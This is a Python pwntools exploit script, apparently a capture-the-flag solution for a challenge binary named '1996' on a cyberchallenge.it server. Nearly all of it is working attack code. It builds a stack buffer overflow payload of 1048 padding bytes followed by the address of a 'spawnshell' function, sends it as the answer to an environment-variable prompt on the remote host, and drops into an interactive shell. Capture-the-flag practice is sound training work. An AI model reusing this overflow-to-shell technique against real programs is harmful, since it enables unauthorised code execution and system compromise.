#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template 1996
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or '1996')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Partial RELRO
# Stack:      No canary found
# NX:         NX enabled
# PIE:        No PIE (0x400000)
# Stripped:   No

offset = 1040

spawnshell = 0x0000000000400897

payload = flat(
    b'A'*offset+b'A'*8,
    spawnshell
)
io = remote("1996.challs.cyberchallenge.it", 9121)

io.sendlineafter(b'Which environment variable do you want to read? ', payload)


io.interactive()

